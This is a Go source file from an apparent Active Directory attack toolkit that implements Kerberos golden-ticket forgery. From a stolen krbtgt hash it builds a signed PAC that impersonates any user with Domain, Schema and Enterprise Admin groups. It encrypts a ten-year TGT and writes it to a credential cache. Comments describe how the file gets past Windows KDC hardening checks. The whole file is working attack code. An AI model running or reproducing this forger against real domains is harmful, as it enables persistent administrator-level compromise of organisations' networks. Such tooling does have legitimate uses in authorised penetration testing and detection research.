package kerberos

import (
	"encoding/binary"
	"encoding/hex"
	"fmt"
	"os"
	"strings"
	"time"

	"github.com/jcmturner/gofork/encoding/asn1"
	"github.com/jcmturner/gokrb5/v8/asn1tools"
	"github.com/jcmturner/gokrb5/v8/credentials"
	"github.com/jcmturner/gokrb5/v8/crypto"
	"github.com/jcmturner/gokrb5/v8/iana/asnAppTag"
	"github.com/jcmturner/gokrb5/v8/iana/flags"
	"github.com/jcmturner/gokrb5/v8/iana/keyusage"
	"github.com/jcmturner/gokrb5/v8/iana/nametype"
	"github.com/jcmturner/gokrb5/v8/messages"
	"github.com/jcmturner/gokrb5/v8/types"

	"github.com/oiweiwei/go-msrpc/msrpc/dtyp"
	"github.com/oiweiwei/go-msrpc/msrpc/pac"
	"github.com/oiweiwei/go-msrpc/ndr"

	"github.com/stingrai-io/stingad/internal/auth"
	"github.com/stingrai-io/stingad/internal/output"
)

// sigKERBChecksumHMACMD5 is the PAC RC4 signature type (KERB_CHECKSUM_HMAC_MD5).
const sigKERBChecksumHMACMD5 = 0xFFFFFF76

// GoldenOptions configures a forged TGT.
type GoldenOptions struct {
	KrbtgtHash string   // krbtgt NT hash (hex) — the RC4 key the TGT is signed/encrypted with
	User       string   // username to impersonate (any value; need not exist)
	RID        uint32   // user RID (default 500 = Administrator)
	DomainSID  string   // domain SID (S-1-5-21-..); looked up via LDAP if empty
	Groups     []uint32 // group RIDs in the PAC
	KVNO       int      // krbtgt key version (default 2)
	Out        string   // output ccache path
}

// ForgeGolden builds a golden-ticket TGT and writes it to a ccache.
func ForgeGolden(opts GoldenOptions) (string, error) {
	ctx := auth.GetContext()
	if ctx == nil {
		return "", fmt.Errorf("authentication context not initialized")
	}
	realm := strings.ToUpper(ctx.Domain)
	netbios := strings.ToUpper(strings.SplitN(ctx.Domain, ".", 2)[0])

	nt, err := hex.DecodeString(opts.KrbtgtHash)
	if err != nil || len(nt) != 16 {
		return "", fmt.Errorf("invalid krbtgt hash (need 32 hex chars): %v", err)
	}

	// Domain SID: provided, or looked up from the domain object over LDAP.
	sidStr := opts.DomainSID
	if sidStr == "" {
		sidStr, err = lookupDomainSID(ctx)
		if err != nil {
			return "", fmt.Errorf("could not determine domain SID (pass --domain-sid): %w", err)
		}
	}
	domainSID, err := dtyp.ParseSID(sidStr)
	if err != nil {
		return "", fmt.Errorf("parse domain SID %q: %w", sidStr, err)
	}
	output.PrintInfo("Realm: %s  NetBIOS: %s  Domain SID: %s", realm, netbios, sidStr)

	groups := opts.Groups
	if len(groups) == 0 {
		groups = []uint32{513, 512, 520, 518, 519} // Domain Users + Domain/Schema/Enterprise/GPCO Admins
	}
	kvno := opts.KVNO
	if kvno == 0 {
		kvno = 2
	}
	rid := opts.RID
	if rid == 0 {
		rid = 500
	}

	// The PAC_REQUESTOR buffer (2021/2022 hardening) must carry the impersonated
	// user's full SID, or an enforcing KDC rejects the TGT (KDC_ERR_TGT_REVOKED).
	requestorSID, err := dtyp.ParseSID(fmt.Sprintf("%s-%d", sidStr, rid))
	if err != nil {
		return "", fmt.Errorf("build requestor SID: %w", err)
	}

	pacBytes, err := buildPAC(netbios, opts.User, rid, domainSID, requestorSID, groups, nt)
	if err != nil {
		return "", fmt.Errorf("build PAC: %w", err)
	}
	output.PrintSuccess("PAC built and signed (%d bytes)", len(pacBytes))

	krbtgtKey := types.EncryptionKey{KeyType: etypeRC4, KeyValue: nt}
	tkt, sessionKey, etp, err := forgeTGT(krbtgtKey, realm, opts.User, pacBytes, kvno)
	if err != nil {
		return "", fmt.Errorf("forge ticket: %w", err)
	}
	output.PrintSuccess("TGT forged for %s@%s (RID %d), valid until %s", opts.User, realm, rid, etp.EndTime.Format("2006-01-02"))

	out := opts.Out
	if out == "" {
		out = strings.ToLower(opts.User) + ".ccache"
	}
	if err := writeTGTCcache(out, realm, opts.User, tkt, sessionKey, etp); err != nil {
		return "", fmt.Errorf("write ccache: %w", err)
	}
	return out, nil
}

const etypeRC4 = 23

// buildPAC assembles a signed PAC (LOGON_INFO + CLIENT_INFO + server/KDC
// signatures) for the impersonated user.
func buildPAC(netbios, user string, rid uint32, domainSID, requestorSID *dtyp.SID, groups []uint32, krbtgtNT []byte) ([]byte, error) {
	now := ftFromTime(time.Now().UTC())
	zero := &dtyp.Filetime{}
	never := &dtyp.Filetime{LowDateTime: 0xFFFFFFFF, HighDateTime: 0x7FFFFFFF}

	gids := make([]*pac.GroupMembership, 0, len(groups))
	for _, g := range groups {
		gids = append(gids, &pac.GroupMembership{RelativeID: g, Attributes: 7}) // MANDATORY|ENABLED_BY_DEFAULT|ENABLED
	}

	// go-msrpc cannot emit a non-null zero-length RPC_UNICODE_STRING (Windows'
	// PAC parser wants the optional string buffers present), so populate them
	// with innocuous values — their content is irrelevant to authorization.
	kvi := &pac.KerberosValidationInfo{
		LogonTime: now, LogoffTime: never, KickOffTime: never,
		PasswordLastSet: now, PasswordCanChange: zero, PasswordMustChange: never,
		EffectiveName: us(user), FullName: us(user), LogonScript: us(user),
		ProfilePath: us(user), HomeDirectory: us(user), HomeDirectoryDrive: us(user),
		UserID: rid, PrimaryGroupID: 513,
		GroupCount: uint32(len(gids)), GroupIDs: gids,
		UserSessionKey: &pac.UserSessionKey{Data: []*pac.CypherBlock{{Data: make([]byte, 8)}, {Data: make([]byte, 8)}}},
		LogonServer:    us(netbios), LogonDomainName: us(netbios), LogonDomainID: domainSID,
		UserAccountControl: 0x00000210, // NORMAL_ACCOUNT | DONT_EXPIRE_PASSWORD
	}

	// Marshal each element, then hand-assemble the container with the SERVER and
	// KDC signature buffers LAST — the layout every working tool (impacket,
	// Rubeus, mimikatz) uses. go-msrpc's PAC.Marshal puts the signatures in the
	// middle, which a Windows KDC rejects (KRB_AP_ERR_MODIFIED) despite valid
	// checksums.
	logon, err := ndr.MarshalWithTypeSerializationV1(ndr.MarshalerPointer(kvi))
	if err != nil {
		return nil, fmt.Errorf("marshal logon info: %w", err)
	}
	// go-msrpc zeroes the NDR type-serialization private-header filler; Windows
	// emits 0xCCCCCCCC there and its PAC parser is strict about it (a 0 filler
	// yields KRB_AP_ERR_MODIFIED). Match the canonical value.
	if len(logon) >= 16 {
		copy(logon[12:16], []byte{0xcc, 0xcc, 0xcc, 0xcc})
	}
	clientInfo, err := ndr.Marshal(&pac.PACClientInfo{ClientID: now, NameLength: uint16(len(user) * 2), Name: user}, ndr.Opaque)
	if err != nil {
		return nil, fmt.Errorf("marshal client info: %w", err)
	}
	attrs, err := ndr.Marshal(&pac.PACAttributesInfo{FlagsLength: 2, Flags: pac.PACWasRequested}, ndr.Opaque)
	if err != nil {
		return nil, fmt.Errorf("marshal attributes: %w", err)
	}
	requestor, err := ndr.Marshal(requestorSID, ndr.Opaque)
	if err != nil {
		return nil, fmt.Errorf("marshal requestor sid: %w", err)
	}
	zeroSig := func() []byte {
		b, _ := ndr.Marshal(&pac.PACSignatureData{SignatureType: sigKERBChecksumHMACMD5, Signature: make([]byte, 16)}, ndr.Opaque)
		return b
	}

	bufs := []pacBuf{
		{0x00000001, logon},
		{0x0000000A, clientInfo},
		{0x00000011, attrs},
		{0x00000012, requestor},
		{0x00000006, zeroSig()}, // server checksum (signed last)
		{0x00000007, zeroSig()}, // KDC checksum
	}

	// Assemble with zero signatures, locate the signature offsets.
	blob, sigOff := assemblePAC(bufs)
	et, err := crypto.GetEtype(etypeRC4)
	if err != nil {
		return nil, err
	}
	srvSig, err := et.GetChecksumHash(krbtgtNT, blob, keyusage.KERB_NON_KERB_CKSUM_SALT)
	if err != nil {
		return nil, err
	}
	copy(blob[sigOff[0x06]+4:], srvSig) // PAC_SIGNATURE_DATA: SignatureType(4) then Signature
	kdcSig, err := et.GetChecksumHash(krbtgtNT, srvSig, keyusage.KERB_NON_KERB_CKSUM_SALT)
	if err != nil {
		return nil, err
	}
	copy(blob[sigOff[0x07]+4:], kdcSig)
	return blob, nil
}

type pacBuf struct {
	typ  uint32
	data []byte
}

// assemblePAC builds the PACTYPE container: cBuffers, Version, the PAC_INFO_BUFFER
// array, then each buffer's data on an 8-byte boundary. Returns the bytes and the
// absolute offset of each buffer's data keyed by type.
func assemblePAC(bufs []pacBuf) ([]byte, map[uint32]int) {
	n := len(bufs)
	headerLen := 8 + n*16 // cBuffers(4)+Version(4) + n*PAC_INFO_BUFFER(16)
	// Compute data offsets (8-byte aligned).
	offsets := make([]int, n)
	pos := headerLen
	for i, b := range bufs {
		if pos%8 != 0 {
			pos += 8 - pos%8
		}
		offsets[i] = pos
		pos += len(b.data)
	}
	out := make([]byte, pos)
	binary.LittleEndian.PutUint32(out[0:], uint32(n))
	binary.LittleEndian.PutUint32(out[4:], 0)
	sigOff := map[uint32]int{}
	for i, b := range bufs {
		h := 8 + i*16
		binary.LittleEndian.PutUint32(out[h:], b.typ)
		binary.LittleEndian.PutUint32(out[h+4:], uint32(len(b.data)))
		binary.LittleEndian.PutUint64(out[h+8:], uint64(offsets[i]))
		copy(out[offsets[i]:], b.data)
		sigOff[b.typ] = offsets[i]
	}
	return out, sigOff
}

// forgeTGT builds the EncTicketPart (carrying the PAC), encrypts it with the
// krbtgt key, and returns the Ticket — mirroring messages.NewTicket but with
// authorization data.
func forgeTGT(krbtgtKey types.EncryptionKey, realm, user string, pacBytes []byte, kvno int) (messages.Ticket, types.EncryptionKey, messages.EncTicketPart, error) {
	cname := types.PrincipalName{NameType: nametype.KRB_NT_PRINCIPAL, NameString: []string{user}}
	sname := types.PrincipalName{NameType: nametype.KRB_NT_SRV_INST, NameString: []string{"krbtgt", realm}}

	et, err := crypto.GetEtype(krbtgtKey.KeyType)
	if err != nil {
		return messages.Ticket{}, types.EncryptionKey{}, messages.EncTicketPart{}, err
	}
	sessionKey, err := types.GenerateEncryptionKey(et)
	if err != nil {
		return messages.Ticket{}, types.EncryptionKey{}, messages.EncTicketPart{}, err
	}

	// AuthorizationData: AD-IF-RELEVANT(1) -> AD-WIN2K-PAC(128) -> PAC bytes.
	innerPAC, err := asn1.Marshal(types.AuthorizationData{{ADType: 128, ADData: pacBytes}})
	if err != nil {
		return messages.Ticket{}, types.EncryptionKey{}, messages.EncTicketPart{}, err
	}
	authData := types.AuthorizationData{{ADType: 1, ADData: innerPAC}}

	f := types.NewKrbFlags()
	types.SetFlag(&f, flags.Forwardable)
	types.SetFlag(&f, flags.Proxiable)
	types.SetFlag(&f, flags.Renewable)
	types.SetFlag(&f, flags.PreAuthent)
	types.SetFlag(&f, flags.Initial)

	now := time.Now().UTC()
	start := now.Add(-10 * time.Minute) // backdate so the ticket is never "not yet valid" under skew
	etp := messages.EncTicketPart{
		Flags:             f,
		Key:               sessionKey,
		CRealm:            realm,
		CName:             cname,
		Transited:         messages.TransitedEncoding{},
		AuthTime:          start,
		StartTime:         start,
		EndTime:           start.AddDate(10, 0, 0),
		RenewTill:         start.AddDate(10, 0, 0),
		AuthorizationData: authData,
	}
	b, err := asn1.Marshal(etp)
	if err != nil {
		return messages.Ticket{}, types.EncryptionKey{}, etp, err
	}
	b = asn1tools.AddASNAppTag(b, asnAppTag.EncTicketPart)

	ed, err := crypto.GetEncryptedData(b, krbtgtKey, keyusage.KDC_REP_TICKET, kvno)
	if err != nil {
		return messages.Ticket{}, types.EncryptionKey{}, etp, err
	}
	tkt := messages.Ticket{TktVNO: 5, Realm: realm, SName: sname, EncPart: ed}
	return tkt, sessionKey, etp, nil
}

// writeTGTCcache writes the forged TGT to a krb5 credential cache.
func writeTGTCcache(path, realm, user string, tkt messages.Ticket, sessionKey types.EncryptionKey, etp messages.EncTicketPart) error {
	tb, err := tkt.Marshal()
	if err != nil {
		return err
	}
	client := types.NewPrincipalName(nametype.KRB_NT_PRINCIPAL, user)
	server := types.PrincipalName{NameType: nametype.KRB_NT_SRV_INST, NameString: []string{"krbtgt", realm}}

	cred := credentials.NewCCacheCredential(realm, client, realm, server, sessionKey, tb)
	cred.AuthTime = etp.AuthTime
	cred.StartTime = etp.StartTime
	cred.EndTime = etp.EndTime
	cred.RenewTill = etp.RenewTill
	cred.TicketFlags = etp.Flags

	blob, err := credentials.NewCCache(realm, client, cred).Marshal()
	if err != nil {
		return err
	}
	return os.WriteFile(path, blob, 0o600)
}

// lookupDomainSID reads the domain object's objectSid over LDAP.
func lookupDomainSID(ctx *auth.Context) (string, error) {
	res, err := ctx.Search("(objectClass=domain)", []string{"objectSid"}, "")
	if err != nil {
		return "", err
	}
	if len(res.Entries) == 0 {
		return "", fmt.Errorf("domain object not found")
	}
	return sidBytesToString(res.Entries[0].GetRawAttributeValue("objectSid"))
}

// sidBytesToString converts a binary SID (LDAP objectSid) to S-1-... form.
func sidBytesToString(b []byte) (string, error) {
	if len(b) < 8 {
		return "", fmt.Errorf("SID too short")
	}
	rev := b[0]
	subCount := int(b[1])
	authority := uint64(0)
	for i := 2; i < 8; i++ {
		authority = authority<<8 | uint64(b[i])
	}
	sid := fmt.Sprintf("S-%d-%d", rev, authority)
	for i := 0; i < subCount; i++ {
		off := 8 + i*4
		if off+4 > len(b) {
			break
		}
		sid += fmt.Sprintf("-%d", binary.LittleEndian.Uint32(b[off:off+4]))
	}
	return sid, nil
}

func us(s string) *dtyp.UnicodeString {
	if s == "" {
		// Windows' KERB_VALIDATION_INFO parser rejects NULL string buffers; an
		// empty Go string makes go-msrpc emit a null pointer. MaximumLength>0 with
		// an empty Buffer forces a present (non-null) pointer that still writes
		// zero characters (Length=0 -> actual_count 0).
		return &dtyp.UnicodeString{Length: 0, MaximumLength: 2, Buffer: ""}
	}
	n := uint16(len([]rune(s)) * 2)
	return &dtyp.UnicodeString{Length: n, MaximumLength: n, Buffer: s}
}

func ftFromTime(t time.Time) *dtyp.Filetime {
	const epochDiff = 116444736000000000 // 100ns intervals 1601->1970
	u := uint64(t.UnixNano()/100) + epochDiff
	return &dtyp.Filetime{LowDateTime: uint32(u), HighDateTime: uint32(u >> 32)}
}
